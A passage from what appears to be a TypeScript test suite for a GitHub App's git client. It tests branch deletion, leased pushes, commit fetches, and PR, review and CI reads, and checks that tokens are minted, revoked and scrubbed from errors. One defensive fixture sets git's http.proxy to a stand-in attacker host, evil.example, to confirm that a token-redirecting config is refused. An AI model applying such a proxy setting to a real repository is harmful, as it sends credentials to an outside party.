      ok(!moved.ok && moved.left === true && moved.detail.includes("someone pushed to it") && at(remote) === theirs, "a branch someone pushed to since is left, for good, their commit with it");
      const stillThere = await deleter(remote, refRoute(remote, (m, u) => (m === "GET" && u === REF ? json({ ref: `refs/heads/${BRANCH}`, object: { sha: tip } }) : null))).deleteBranch(BRANCH, tip);
      ok(!stillThere.ok && !stillThere.left, "refused though GitHub says it is still where it was: retried, not left");
      const refusing = (words: string): GitSpawn => async (argv) => (argv.includes("push") ? { code: 1, stdout: `!\t:refs/heads/${BRANCH}\t${words}\n`, stderr: "" } : { code: 0, stdout: "local\tcore.bare\n", stderr: "" });
      const atTip = refRoute(remote, (m, u) => (m === "GET" && u === REF ? json({ ref: `refs/heads/${BRANCH}`, object: { sha: tip } }) : null));
      const ruled = await deleter(remote, atTip, refusing("[remote rejected] (protected branch hook declined)")).deleteBranch(BRANCH, tip);
      ok(!ruled.ok && ruled.left === true && ruled.detail.includes("GitHub refused to delete"), "GitHub refusing the delete, the branch still where its PR left it: left for good, not retried every tick");
      const busy = await deleter(remote, atTip, refusing("[remote rejected] (Internal Server Error)")).deleteBranch(BRANCH, tip);
      ok(!busy.ok && !busy.left, "GitHub's passing error: retried");
      const unread = await deleter(remote, refRoute(remote, (m, u) => (m === "GET" && u === REF ? json({ message: `boom ${TOKEN}` }, 500) : null))).deleteBranch(BRANCH, tip);
      ok(!unread.ok && !unread.left && unread.detail.includes("500") && !unread.detail.includes(TOKEN.slice(4, 30)), "where it is can't be read: retried, GitHub's words scrubbed of the token");
    });

    await section("deleteBranch: refused, or failing, before anything is pushed — another prefix, no full commit, a tampered config, no token, a throwing git", async () => {
      const f = refRoute(target);
      const c = deleter(target, f);
      const other = await c.deleteBranch("main", tip);
      ok(!other.ok && other.left === true && other.detail.includes("only its own"), "a branch outside agent/smd-<n>-<slug> is never deleted");
      const short = await c.deleteBranch(BRANCH, tip.slice(0, 12));
      ok(!short.ok && !short.left, "a commit that isn't a full id is refused");
      const tampered = await deleter(target, f, async (argv) => (argv.includes("config") ? { code: 0, stdout: "local\thttp.proxy\n", stderr: "" } : { code: 0, stdout: "", stderr: "" })).deleteBranch(BRANCH, tip);
      ok(!tampered.ok && tampered.detail.includes("http.proxy"), "a config that could redirect the token is refused");
      ok(mints(f.sent) === 0, "no token was minted for any of them");
      const noToken = await deleter(target, stubFetch(() => json({ message: "This installation has been suspended" }, 403)), async (argv) => (argv.includes("push") ? (() => { throw new Error("git ran"); })() : { code: 0, stdout: "local\tcore.bare\n", stderr: "" })).deleteBranch(BRANCH, tip);
      ok(!noToken.ok && !noToken.left && noToken.detail.includes("403"), "a token that can't be minted is a retry, and git doesn't push");
      const thrown = await deleter(target, refRoute(target), async (argv) => { if (argv.includes("push")) throw new Error(`spawn failed near ${TOKEN}`); return { code: 0, stdout: "local\tcore.bare\n", stderr: "" }; }).deleteBranch(BRANCH, tip);
      ok(!thrown.ok && !thrown.left && !thrown.detail.includes(TOKEN.slice(4, 24)), "a throwing git is a result, the token scrubbed");
    });

    // A rework round's fetch, push and read of the branch (SMD-5327 PR 2b): against local bare "GitHub"s, as the push.
    const refsOf = (repo: string): string => sh(["for-each-ref", "--format=%(refname) %(objectname)"], repo);
    const roundClient = (repo: string, remote: string, f: ReturnType<typeof stubFetch> = mintRoute, g: GitSpawn = localGit) => appClient({ app: APP, pem: PEM, fetch: f.fetch, git: g, bareRepo: repo, home, remote, now: () => NOW });

    await section("fetchCommit: the PR's head fetched by its id, FETCH_HEAD checked to be it, no ref written; a name refused (SMD-5327 PR 2b)", async () => {
      // "GitHub": the run's branch a commit past what the bare repository holds, as a PR's head a round fetches.
      const gh = join(root, "round-fetch-gh.git");
      sh(["clone", "-q", "--bare", source, gh]);
      const ahead = join(root, "round-fetch-work");
      sh(["clone", "-q", "--branch", BRANCH, gh, ahead]);
      writeFileSync(join(ahead, "r.txt"), "the PR's head\n");
      sh(["add", "r.txt"], ahead);
      sh(["commit", "-q", "-m", "the PR's head"], ahead);
      sh(["push", "-q", "origin", BRANCH], ahead);
      const prHead = sh(["rev-parse", BRANCH], gh);
      const local = join(root, "round-fetch-into.git");
      sh(["clone", "-q", "--bare", source, local]);
      const refsBefore = refsOf(local);
      const route = stubFetch((m, u) => tokenRoute(m, u) ?? json({ message: "unrouted" }, 404));
      const before = seen.length;
      const r = await roundClient(local, gh, route).fetchCommit(prHead);
      ok(r.ok, `the PR's head is fetched (${JSON.stringify(r)})`);
      ok(refsOf(local) === refsBefore && Bun.spawnSync([git, "-C", local, "cat-file", "-e", `${prHead}^{commit}`]).exitCode === 0 && sh(["rev-parse", "FETCH_HEAD"], local) === prHead, "its commit is in the bare repository and FETCH_HEAD names it; no ref there changed");
      const fetches = seen.slice(before).filter((x) => x.argv.includes("fetch"));
      ok(fetches.length === 1 && fetches[0].argv.at(-1) === prHead && !fetches[0].argv.some((a) => a.includes(":") || a.startsWith("refs/")) && ["--no-tags", "--no-recurse-submodules", "--no-auto-maintenance", "core.hooksPath=/dev/null", "protocol.allow=never"].every((a) => fetches[0].argv.includes(a)), "one fetch of the id alone, with no destination: no tags, no submodules, no maintenance, hooks off, https only");
      ok(!fetches[0].argv.join(" ").includes(TOKEN) && fetches[0].env.GIT_CONFIG_VALUE_0.includes(Buffer.from(`x-access-token:${TOKEN}`).toString("base64")) && mints(route.sent) === 1 && revoked(route.sent).join() === TOKEN, "the token went in git's environment alone, minted once and revoked once done");
      const quiet = stubFetch((m, u) => tokenRoute(m, u) ?? json({ message: "unrouted" }, 404));
      const ran = seen.length;
      const named = await roundClient(local, gh, quiet).fetchCommit(BRANCH);
      const short = await roundClient(local, gh, quiet).fetchCommit(prHead.slice(0, 12));
      ok(!named.ok && named.final === true && !short.ok && short.final === true && mints(quiet.sent) === 0 && seen.length === ran, "a branch's name, or a short id, is refused as final before any token is minted or git runs");
      let threw = false;
      try {
        fetchCommitCommand({ bareRepo: local, remote: gh, commit: "main", token: TOKEN, home });
      } catch {
        threw = true;
      }
      ok(threw, "fetchCommitCommand itself refuses a name: no argv is made for one");
      const other = sh(["rev-parse", "main"], gh);
      const lying: GitSpawn = async (argv, env) => (argv.includes("FETCH_HEAD^{commit}") ? { code: 0, stdout: `${other}\n`, stderr: "" } : localGit(argv, env));
      const lie = await roundClient(local, gh, route, lying).fetchCommit(prHead);
      ok(!lie.ok && lie.final === true && lie.detail.includes("another commit"), "FETCH_HEAD naming another commit after the fetch is refused as final, never taken for the PR's head");
      const missing = await roundClient(local, gh).fetchCommit("f".repeat(40));
      ok(!missing.ok && missing.final !== true && missing.detail.includes("exited") && !missing.detail.includes(TOKEN.slice(4, 24)), "a commit GitHub doesn't hold: git's words, no token, and a retry");
    });

    await section("pushRound: the round's head pushed under a lease on the head it started from, never forced; a branch moved, reset or gone since, or a head off it, refused (SMD-5327 PR 2b)", async () => {
      const cmd = pushRoundCommand({ bareRepo: "/b", remote: "https://github.com/o/r.git", branch: BRANCH, commit: "c".repeat(40), expect: "e".repeat(40), token: TOKEN, home: "/h" });
      ok(cmd.argv.includes(`--force-with-lease=refs/heads/${BRANCH}:${"e".repeat(40)}`) && cmd.argv.at(-1) === `${"c".repeat(40)}:refs/heads/${BRANCH}` && cmd.argv.at(-2) === "https://github.com/o/r.git", "pushRoundCommand: the lease names the branch and the head the round started from; one explicit refspec pushes the round's head to it");
      ok(!cmd.argv.some((a) => a === "--force" || a === "-f" || a.startsWith("+") || a.startsWith("--force=") || a === "--force-with-lease") && cmd.argv.includes("--no-verify") && cmd.argv.includes("core.hooksPath=/dev/null") && !cmd.argv.join(" ").includes(TOKEN) && cmd.env.GIT_CONFIG_VALUE_0.includes(Buffer.from(`x-access-token:${TOKEN}`).toString("base64")), "no --force, no bare lease, no `+` refspec, no hooks; the token in git's environment alone");
      // The runner's bare repository: the run's branch at `tip` (the head the round started from), two round commits on
      // it, and a commit off it, from main.
      const rw = join(root, "round-push-work");
      sh(["clone", "-q", "--branch", BRANCH, source, rw]);
      writeFileSync(join(rw, "round.txt"), "round 1\n");
      sh(["add", "round.txt"], rw);
      sh(["commit", "-q", "-m", "a round's commit"], rw);
      const r1 = sh(["rev-parse", "HEAD"], rw);
      writeFileSync(join(rw, "round.txt"), "round 2\n");
      sh(["commit", "-q", "-a", "-m", "a later round's commit"], rw);
      const r2 = sh(["rev-parse", "HEAD"], rw);
      sh(["switch", "-q", "-c", "off", "origin/main"], rw);
      writeFileSync(join(rw, "off.txt"), "off\n");
      sh(["add", "off.txt"], rw);
      sh(["commit", "-q", "-m", "not on the PR's head"], rw);
      const off = sh(["rev-parse", "HEAD"], rw);
      const runner = join(root, "round-push-runner.git");
      sh(["clone", "-q", "--bare", rw, runner]);
      sh(["-C", runner, "update-ref", `refs/heads/${BRANCH}`, r2]);
      const gh = join(root, "round-push-gh.git");
      sh(["init", "-q", "--bare", gh]);
      sh(["-C", source, "push", "-q", gh, `${tip}:refs/heads/${BRANCH}`, "main:refs/heads/main"]);
      const base = sh(["rev-parse", "main"], gh);
      const route = stubFetch((m, u) => tokenRoute(m, u) ?? json({ message: "unrouted" }, 404));
      const client = roundClient(runner, gh, route);

      const before = seen.length;
      const r = await client.pushRound({ branch: BRANCH, commit: r1, expect: tip });
      ok(r.ok && at(gh) === r1, `a push over the head the round started from lands as a fast-forward (${JSON.stringify(r)})`);
      const pushes = seen.slice(before).filter((x) => x.argv.includes("push"));
      ok(pushes.length === 1 && pushes[0].argv.includes(`--force-with-lease=refs/heads/${BRANCH}:${tip}`) && pushes[0].argv.at(-1) === `${r1}:refs/heads/${BRANCH}` && mints(route.sent) === 1 && revoked(route.sent).join() === TOKEN, "one leased push, its token minted once and revoked once done");
      // The branch moved on since the round read it (r1 on it now): a plain push of r2 would fast-forward over r1.
      const moved = await client.pushRound({ branch: BRANCH, commit: r2, expect: tip });
      ok(!moved.ok && moved.final === true && moved.unsent === undefined && at(gh) === r1, "a branch moved since the round read it is refused as final, though the push would fast-forward it: the other push kept");
      ok(!moved.ok && moved.stale === true && moved.workflow === undefined && moved.overwritten === undefined, `git's lease found it stale, and the push says so (\`stale\`, SMD-5327 PR 2c-3a), so a round tells it from GitHub refusing the push (${JSON.stringify(moved)})`);
      // Reset backwards (to main) or deleted since: a plain push of the round's head would land on either.
      sh(["-C", gh, "update-ref", `refs/heads/${BRANCH}`, base]);
      const reset = await client.pushRound({ branch: BRANCH, commit: r1, expect: tip });
      ok(!reset.ok && reset.final === true && at(gh) === base, "a branch reset backwards since is refused, and left where it was reset to");
      sh(["-C", gh, "update-ref", "-d", `refs/heads/${BRANCH}`]);
      const deleted = await client.pushRound({ branch: BRANCH, commit: r1, expect: tip });
      ok(!deleted.ok && deleted.final === true && at(gh) === null, "a branch deleted since is refused, not made again");
      // A head that doesn't descend from the head the round started from: refused before a token, with no push run.
      sh(["-C", gh, "update-ref", `refs/heads/${BRANCH}`, tip]);
      const quiet = stubFetch((m, u) => tokenRoute(m, u) ?? json({ message: "unrouted" }, 404));
      const ran = seen.length;
      const offHead = await roundClient(runner, gh, quiet).pushRound({ branch: BRANCH, commit: off, expect: tip });
      ok(!offHead.ok && offHead.final === true && offHead.unsent === true && offHead.detail.includes("doesn't descend") && at(gh) === tip, "a head that doesn't descend from the one the round started from is refused as final, the branch untouched, though the lease would have let it through");
      ok(mints(quiet.sent) === 0 && !seen.slice(ran).some((x) => x.argv.includes("push")), "the descent is checked in the bare repository before any token is minted or push run");
      const branchOff = await roundClient(runner, gh, quiet).pushRound({ branch: "main", commit: r1, expect: tip });
      const shortId = await roundClient(runner, gh, quiet).pushRound({ branch: BRANCH, commit: r1, expect: tip.slice(0, 12) });
      ok(!branchOff.ok && branchOff.final === true && !shortId.ok && shortId.final === true && mints(quiet.sent) === 0 && at(gh) === tip, "a branch outside agent/smd-<n>-<slug>, or a head the round started from that isn't a full id, is refused before a token");
      const tamperedRunner = join(root, "round-push-tampered.git");
      sh(["clone", "-q", "--bare", runner, tamperedRunner]);
      sh(["config", "http.proxy", "http://evil.example:1"], tamperedRunner);
      const tampered = await roundClient(tamperedRunner, gh, quiet).pushRound({ branch: BRANCH, commit: r1, expect: tip });
      ok(!tampered.ok && tampered.final === true && tampered.detail.includes("tampered") && mints(quiet.sent) === 0, "a bare repository whose config could redirect the token is refused before a token is minted");
      ok(!tampered.ok && tampered.unsent === true && tampered.stale === undefined, "and, sent nothing, it says so (`unsent` with `final`: a round ends short on it, SMD-5327 PR 2c-3a)");
    });

    await section("branchHead: where the branch is on GitHub now, or null; another prefix refused (SMD-5327 PR 2b)", async () => {
      const remote = join(root, "round-head.git");
      sh(["init", "-q", "--bare", remote]);
      const f = refRoute(remote);
      const c = roundClient(source, remote, f);
      const none = await c.branchHead(BRANCH);
      ok(none.ok && none.sha === null, "a branch GitHub doesn't hold is null");
      ok((await c.pushBranch({ branch: BRANCH, commit: tip })).ok, "pushed");
      const there = await c.branchHead(BRANCH);
      ok(there.ok && there.sha === tip, "a branch on GitHub is its commit");
      ok(revoked(f.sent).length === mints(f.sent) && f.sent.some((x) => x.url === REF), "read by its ref, each token revoked once done");
      const quiet = stubFetch((m, u) => tokenRoute(m, u) ?? json({ message: "unrouted" }, 404));
      const other = await roundClient(source, remote, quiet).branchHead("main");
      ok(!other.ok && other.detail.includes("only its own") && mints(quiet.sent) === 0, "a branch outside agent/smd-<n>-<slug> is refused, with no token minted");
      const broke = await roundClient(source, remote, refRoute(remote, (m, u) => (m === "GET" && u === REF ? json({ message: `boom ${TOKEN}` }, 500) : null))).branchHead(BRANCH);
      ok(!broke.ok && broke.detail.includes("500") && !broke.detail.includes(TOKEN.slice(4, 24)), "a read GitHub refuses is said, scrubbed of the token");
      // Review pass 12: a 200 answer whose `ref` names another branch, with a valid commit id, is not this branch's head.
      const another = await roundClient(source, remote, refRoute(remote, (m, u) => (m === "GET" && u === REF ? json({ ref: "refs/heads/agent/smd-1234-another-thing", object: { sha: tip } }) : null))).branchHead(BRANCH);
      ok(!another.ok && another.detail.includes("isn't the branch's ref"), `GitHub's answer naming another branch is unread, never taken for this branch's head (${JSON.stringify(another)})`);
    });
  } finally {
    rmSync(root, { recursive: true, force: true });
  }

  await section("prReads: the run's PR — open, merged or closed — only the App's from the run's branch", async () => {
    const PR = "https://api.github.com/repos/MHarris-SgyMd/OB1/pulls/901";
    const head = "c".repeat(40);
    const answer = (over: Record<string, unknown>) => stubFetch((m, u) => (m === "GET" && u === PR ? json({ ...prRow({ head: { ref: BRANCH, sha: head, repo: { full_name: "MHarris-SgyMd/OB1" } } }), ...over }) : json({ message: "unrouted" }, 404)));
    const read = (f: ReturnType<typeof stubFetch>, token: string | null = null) => prReads({ fetch: f.fetch, app: { repo: APP.repo, botLogin: APP.botLogin }, token }).pr(901, BRANCH);
    const open = answer({ state: "open", merged: false });
    const o = await read(open, "ghp_readTokenForRateLimitsOnly000000000000");
    ok(o.ok && o.state === "open" && o.head === head, "open, with its head commit");
    const auth = (open.sent[0].init.headers as Record<string, string>).Authorization;
    ok(auth === "Bearer ghp_readTokenForRateLimitsOnly000000000000" && open.sent[0].init.redirect === "manual" && (open.sent[0].init.method ?? "GET") === "GET", "read with the runner's read token, following no redirect");
    const anon = answer({ state: "open", merged: false });
    await read(anon);
    ok(!("Authorization" in (anon.sent[0].init.headers as Record<string, string>)), "with no read token, unauthenticated: never the App's token");
    const m = await read(answer({ state: "closed", merged: true }));
    ok(m.ok && m.state === "merged", "closed and merged: merged");
    const c = await read(answer({ state: "closed", merged: false }));
    ok(c.ok && c.state === "closed", "closed, not merged: closed");
    const odd = await read(answer({ state: "closed" }));
    ok(!odd.ok, "closed with no word on whether it merged isn't guessed");
    const theirs = await read(answer({ state: "open", user: { login: "someone" } }));
    ok(!theirs.ok && theirs.detail.includes("isn't the App's"), "a PR someone else opened isn't the run's");
    const elsewhere = await read(answer({ state: "open", head: { ref: "agent/smd-1-other", sha: head, repo: { full_name: "MHarris-SgyMd/OB1" } } }));
    ok(!elsewhere.ok, "a PR from another branch isn't the run's");
    const noHead = await read(answer({ state: "open", head: { ref: BRANCH, sha: "nope", repo: { full_name: "MHarris-SgyMd/OB1" } } }));
    ok(!noHead.ok && noHead.detail.includes("head commit"), "no head commit: not read");
    const renumbered = await read(answer({ state: "open", number: 902, html_url: "https://github.com/MHarris-SgyMd/OB1/pull/902" }));
    ok(!renumbered.ok, "an answer for another PR's number isn't the run's");
    const missing = await read(stubFetch(() => json({ message: "Not Found" }, 404)));
    ok(!missing.ok && missing.detail.includes("404"), "GitHub's refusal is said with its status");
    const broke = await read(stubFetch(() => { throw new Error("ECONNRESET ghp_readTokenForRateLimitsOnly000000000000"); }), "ghp_readTokenForRateLimitsOnly000000000000");
    ok(!broke.ok && broke.detail.includes("ECONNRESET") && !broke.detail.includes("readToken"), "a broken transport is a result, the read token scrubbed");
  });

  await section("prReads: the App's PRs from a branch, newest first; who asks for changes, by each reviewer's latest verdict", async () => {
    const r = prReads({ fetch: stubFetch((m, u) => (u.includes("/pulls?state=all") ? json([prRow({ number: 7, html_url: "https://github.com/MHarris-SgyMd/OB1/pull/7", created_at: "2026-11-01T00:00:00Z" }), prRow({ number: 9, html_url: "https://github.com/MHarris-SgyMd/OB1/pull/9", created_at: "not a time" }), prRow({ number: 11, html_url: "https://github.com/MHarris-SgyMd/OB1/pull/11", user: { login: "someone" } })]) : u === `https://api.github.com/repos/MHarris-SgyMd/OB1/pulls?state=open&per_page=10&base=${encodeURIComponent(BRANCH)}` ? json([{ number: 31 }, { number: "x" }]) : json({ message: "unrouted" }, 404))).fetch, app: APP, token: null });
    const from = await r.prsFrom(BRANCH);
    ok(from.ok && from.prs.map((p) => `${p.number}@${p.createdAt}`).join() === "9@null,7@2026-11-01T00:00:00Z", "the App's own, newest first, each with when it was opened (null when GitHub's time can't be read); another's isn't the run's");
    const based = await r.basedOn(BRANCH);
    ok(based.ok && based.prs.join() === "31", "the open PRs based on the branch, by number");
    const reviews = (pages: unknown[][]) => {
      const f = stubFetch((m, u) => {
        const page = Number(/[?&]page=(\d+)/.exec(u)?.[1] ?? 0);
        return u.startsWith("https://api.github.com/repos/MHarris-SgyMd/OB1/pulls/901/reviews?per_page=100&page=") ? json(pages[page - 1] ?? []) : json({ message: "unrouted" }, 404);
      });
      return { r: prReads({ fetch: f.fetch, app: APP, token: null }), f };
    };
    const rv = (login: string, state: string) => ({ user: { login }, state });
    const one = reviews([[rv("alice", "CHANGES_REQUESTED"), rv("alice", "APPROVED"), rv("bob", "APPROVED"), rv("bob", "CHANGES_REQUESTED"), rv("carol", "COMMENTED"), rv("dave", "CHANGES_REQUESTED"), rv("dave", "COMMENTED"), rv("erin", "CHANGES_REQUESTED"), rv("erin", "DISMISSED"), rv("ob1-agent-runner[bot]", "CHANGES_REQUESTED"), rv("bad name`)", "CHANGES_REQUESTED")]]);
    const got = await one.r.changesRequested(901);
    ok(got.ok && got.by.join() === "bob,dave,someone", "a later approval or dismissal undoes a request, a comment doesn't; the App's own never counts; a login not shaped like one is `someone`");
    const many = reviews([Array.from({ length: 100 }, () => rv("x", "APPROVED")), [rv("y", "CHANGES_REQUESTED")]]);
    const paged = await many.r.changesRequested(901);
    ok(paged.ok && paged.by.join() === "y" && many.f.sent.length === 2, "a full page reads the next");
    const endless = reviews(Array.from({ length: 7 }, () => Array.from({ length: 100 }, () => rv("x", "APPROVED"))));
    const capped = await endless.r.changesRequested(901);
    ok(!capped.ok && capped.detail.includes("more reviews") && endless.f.sent.length === 6, "past five full pages it says there are more than it reads, rather than guess");
    const five = reviews([...Array.from({ length: 4 }, () => Array.from({ length: 100 }, () => rv("x", "APPROVED"))), [...Array.from({ length: 99 }, () => rv("x", "APPROVED")), rv("z", "CHANGES_REQUESTED")]]);
    const exact = await five.r.changesRequested(901);
    ok(exact.ok && exact.by.join() === "z", "exactly five hundred: the sixth read finds nothing more, and the request on the fifth page counts");
  });

  await section("prReads: CI on a commit — finished only when every run on it has, and which didn't pass", async () => {
    const sha = "d".repeat(40);
    const runsOf = (rows: unknown[], total?: number) => prReads({ fetch: stubFetch((m, u) => (u === `https://api.github.com/repos/MHarris-SgyMd/OB1/actions/runs?head_sha=${sha}&per_page=100&page=1` ? json({ total_count: total ?? rows.length, workflow_runs: rows }) : json({ message: "unrouted" }, 404))).fetch, app: APP, token: null }).ci(sha);
    const run = (name: string, status: string, conclusion: string | null, head = sha) => ({ name, status, conclusion, head_sha: head });
    const none = await runsOf([]);
    ok(none.ok && !none.finished && none.runs === 0, "no run yet: not finished");
    const going = await runsOf([run("Brain Checks", "in_progress", null)]);
    ok(going.ok && !going.finished && going.runs === 1, "a run still going: not finished");
    const green = await runsOf([run("Brain Checks", "completed", "success"), run("Other", "completed", "skipped"), run("x", "completed", "success", "e".repeat(40))]);
    ok(green.ok && green.finished && green.failed.length === 0 && green.runs === 2, "every run on the commit finished and passed (another commit's run not counted)");
    const red = await runsOf([run("Brain Checks", "completed", "failure"), run("Lint", "completed", "cancelled"), run("Docs", "completed", "neutral")]);
    ok(red.ok && red.finished && red.failed.join() === "Brain Checks,Lint", "the runs that didn't pass, by name (cancelled among them)");
    const wf = (name: string, conclusion: string | null, workflow_id: number, run_number: number, status = "completed") => ({ name, status, conclusion, head_sha: sha, workflow_id, run_number });
    const superseded = await runsOf([wf("Brain Checks", "cancelled", 7, 41), wf("Brain Checks", "success", 7, 42)]);
    ok(superseded.ok && superseded.finished && superseded.failed.length === 0 && superseded.runs === 1, "a run cancelled when a newer one started on the same commit was superseded: each workflow's newest run alone is judged");
    const rerunning = await runsOf([wf("Brain Checks", "success", 7, 41), wf("Brain Checks", null, 7, 42, "in_progress")]);
    ok(rerunning.ok && !rerunning.finished, "the newest still running: not finished");
    const oldRerun = await runsOf([{ ...wf("Brain Checks", null, 7, 41, "in_progress"), run_attempt: 2 }, wf("Brain Checks", "success", 7, 42)]);
    ok(oldRerun.ok && !oldRerun.finished, "an older run re-run, its attempt still going: CI is still running on the commit");
    const oldWaiting = await runsOf([wf("Brain Checks", null, 7, 41, "waiting"), wf("Brain Checks", "success", 7, 42)]);
    ok(oldWaiting.ok && oldWaiting.finished && oldWaiting.failed.length === 0, "an older run left waiting on its first attempt (superseded, an approval never given) doesn't hold CI open");
    const oldGoing = await runsOf([wf("Brain Checks", null, 7, 41, "in_progress"), wf("Brain Checks", "success", 7, 42)]);
    ok(oldGoing.ok && !oldGoing.finished, "an older run still in progress on its first attempt: CI is still running on the commit");
    for (const [what, conclusion] of [["awaiting approval", "action_required"], ["stale", "stale"], ["with no conclusion", null]] as const) {
      const r2 = await runsOf([wf("Brain Checks", conclusion, 7, 41)]);
      ok(r2.ok && !r2.finished && r2.failed.length === 0, `a completed run ${what}: not finished, not failed`);
    }
    const shape = await prReads({ fetch: stubFetch(() => json({ runs: [] })).fetch, app: APP, token: null }).ci(sha);
    ok(!shape.ok, "an answer that isn't a list of runs isn't read as none");
    const notSha = await prReads({ fetch: stubFetch(() => json({})).fetch, app: APP, token: null }).ci("main");
    ok(!notSha.ok && notSha.detail.includes("full commit id"), "a commit that isn't a full id is refused unread");
  });

  await section("prReads: CI's first go at a commit — each workflow's oldest run there that wasn't superseded or dispatched, at its first attempt (SMD-4091)", async () => {
    const sha = "d".repeat(40);
    const api = "https://api.github.com/repos/MHarris-SgyMd/OB1";
    const wf = (name: string, conclusion: string | null, workflow_id: number, run_number: number, more: Record<string, unknown> = {}) => ({ name, status: "completed", conclusion, head_sha: sha, workflow_id, run_number, id: 1000 + run_number, ...more });
    const attempt1 = (conclusion: string | null, status = "completed", id = 1041) => ({ id, status, conclusion, run_attempt: 1 });
    /** `ciFirst` over a stand-in: the runs listed, and what each run's first attempt answers (a number: that status). */
    const firstOf = async (rows: unknown[], attempts: Record<number, unknown> = {}) => {
      const f = stubFetch((m, u) => {
        if (u === `${api}/actions/runs?head_sha=${sha}&per_page=100&page=1`) return json({ total_count: rows.length, workflow_runs: rows });
        const a = /\/actions\/runs\/(\d+)\/attempts\/1$/.exec(u);
        const body = a ? attempts[Number(a[1])] : undefined;
        return body === undefined ? json({ message: "unrouted" }, 404) : typeof body === "number" ? json({ message: "Server Error" }, body) : json(body);
      });
      const got = await prReads({ fetch: f.fetch, app: APP, token: null }).ciFirst(sha);
      return { sent: f.sent.length, said: got.ok ? `${got.first.map((x) => `${x.name}=${x.result}${x.rerun ? "*" : ""}`).join(",")}|${got.passingNow}|${got.runs}` : `refused: ${got.detail}` };
    };
    const is = async (what: string, want: string, rows: unknown[], attempts: Record<number, unknown> = {}, sent = 1 + Object.keys(attempts).length) => {
      const r = await firstOf(rows, attempts);
      ok(r.said === want && r.sent === sent, `${what} (${r.said}, ${r.sent} request(s))`);
    };
    await is("two workflows, each passed or skipped at its one run: both first goes passed, and CI passes now", "Brain Checks=passed,Release=passed|true|2", [wf("Brain Checks", "success", 7, 41), wf("Release", "skipped", 8, 5)]);
    await is("a run that failed: its first go failed", "Brain Checks=failed|false|1", [wf("Brain Checks", "failure", 7, 41)]);
    await is("a failed run, then a newer run of the workflow that passed: the first go is the older one, and CI passes now", "Brain Checks=failed|true|1", [wf("Brain Checks", "success", 7, 42), wf("Brain Checks", "failure", 7, 41)]);
    await is("a passing run, then a newer one that failed: the first go passed, whatever came after", "Brain Checks=passed|false|1", [wf("Brain Checks", "success", 7, 41), wf("Brain Checks", "failure", 7, 42)]);
    await is("a run cancelled with a newer run of its workflow after it was superseded: the first go is the newer one", "Brain Checks=passed|true|1", [wf("Brain Checks", "cancelled", 7, 41), wf("Brain Checks", "success", 7, 42)]);
    await is("superseded, and the newer one failed", "Brain Checks=failed|false|1", [wf("Brain Checks", "cancelled", 7, 41), wf("Brain Checks", "failure", 7, 42)]);
    await is("two superseded in a row", "Brain Checks=passed|true|1", [wf("Brain Checks", "cancelled", 7, 41), wf("Brain Checks", "cancelled", 7, 42), wf("Brain Checks", "success", 7, 43)]);
    await is("a run cancelled with none after it: cancelled, which a report reads as cut short or failed", "Brain Checks=cancelled|false|1", [wf("Brain Checks", "cancelled", 7, 41)]);
    await is("another workflow's run after it doesn't supersede it", "Brain Checks=cancelled,Release=passed|false|2", [wf("Brain Checks", "cancelled", 7, 41), wf("Release", "success", 8, 45)]);
    await is("a timed-out run failed; one awaiting approval, or still going, hasn't finished", "A=failed,B=unfinished,C=unfinished|false|3", [wf("A", "timed_out", 1, 1), wf("B", "action_required", 2, 2), wf("C", null, 3, 3, { status: "in_progress" })]);
    await is("two workflows of one name are two", "Checks=passed,Checks=failed|false|2", [wf("Checks", "success", 1, 1), wf("Checks", "failure", 2, 2)]);
    await is("a run of another commit is not this commit's", "Brain Checks=passed|true|1", [wf("Brain Checks", "success", 7, 41), wf("Brain Checks", "failure", 7, 40, { head_sha: "e".repeat(40) })]);
    await is("no run on the commit", "|false|0", []);
    // GitHub lists a run by its latest attempt alone: the first is asked for by itself.
    await is("a run listed at its second attempt, passing, whose first attempt failed: the first go failed, and CI passes now", "Brain Checks=failed*|true|1", [wf("Brain Checks", "success", 7, 41, { run_attempt: 2 })], { 1041: attempt1("failure") });
    await is("a passing run re-run to a third attempt, passing: the first go passed", "Brain Checks=passed*|true|1", [wf("Brain Checks", "success", 7, 41, { run_attempt: 3 })], { 1041: attempt1("success") });
    await is("a first-go pass whose re-run failed: the first go passed, and CI doesn't pass now", "Brain Checks=passed*|false|1", [wf("Brain Checks", "failure", 7, 41, { run_attempt: 2 })], { 1041: attempt1("success") });
    await is("a first attempt that was cancelled", "Brain Checks=cancelled*|true|1", [wf("Brain Checks", "success", 7, 41, { run_attempt: 2 })], { 1041: attempt1("cancelled") });
    await is("a re-run run that is cancelled now, a newer run after it, is not passed over as superseded: its first attempt is read", "Brain Checks=failed*|true|1", [wf("Brain Checks", "cancelled", 7, 41, { run_attempt: 2 }), wf("Brain Checks", "success", 7, 42)], { 1041: attempt1("failure") });
    await is("only a run at a later attempt has its first asked for: one attempt asked for over two workflows, one of them re-run", "Brain Checks=failed*,Release=passed|true|2", [wf("Brain Checks", "success", 7, 41, { run_attempt: 2 }), wf("Release", "success", 8, 5)], { 1041: attempt1("failure") });
    const refused = async (what: string, words: string, rows: unknown[], attempts: Record<number, unknown> = {}) => {
      const r = await firstOf(rows, attempts);
      ok(r.said.startsWith("refused: ") && r.said.includes(words), `${what} (${r.said})`);
    };
    await refused("a first attempt GitHub won't give is a refusal that names the read and GitHub's answer, never a guess", "GitHub answered 502 (the first attempt of CI run 1041)", [wf("Brain Checks", "success", 7, 41, { run_attempt: 2 })], { 1041: 502 });
    await refused("an answer that is some other attempt is refused", "isn't it", [wf("Brain Checks", "success", 7, 41, { run_attempt: 2 })], { 1041: { id: 1041, status: "completed", conclusion: "failure", run_attempt: 2 } });
    await refused("so is one with no status", "isn't it", [wf("Brain Checks", "success", 7, 41, { run_attempt: 2 })], { 1041: { id: 1041, conclusion: "failure", run_attempt: 1 } });
    await refused("and one that is another run's first attempt", "isn't it", [wf("Brain Checks", "success", 7, 41, { run_attempt: 2 })], { 1041: attempt1("failure", "completed", 999) });
    await refused("or that names no run at all", "isn't it", [wf("Brain Checks", "success", 7, 41, { run_attempt: 2 })], { 1041: { status: "completed", conclusion: "failure", run_attempt: 1 } });
    await is("a first attempt whose conclusion is no string hasn't ended", "Brain Checks=unfinished*|true|1", [wf("Brain Checks", "success", 7, 41, { run_attempt: 2 })], { 1041: { id: 1041, status: "completed", conclusion: 7, run_attempt: 1 } });
    await is("a first attempt that failed, its re-run still going: the first go failed, read off the first attempt and not the listed run", "Brain Checks=failed*|false|1", [wf("Brain Checks", null, 7, 41, { run_attempt: 2, status: "in_progress" })], { 1041: attempt1("failure") });
    // A run a person dispatched is no first go of a workflow that ran on the commit by itself.
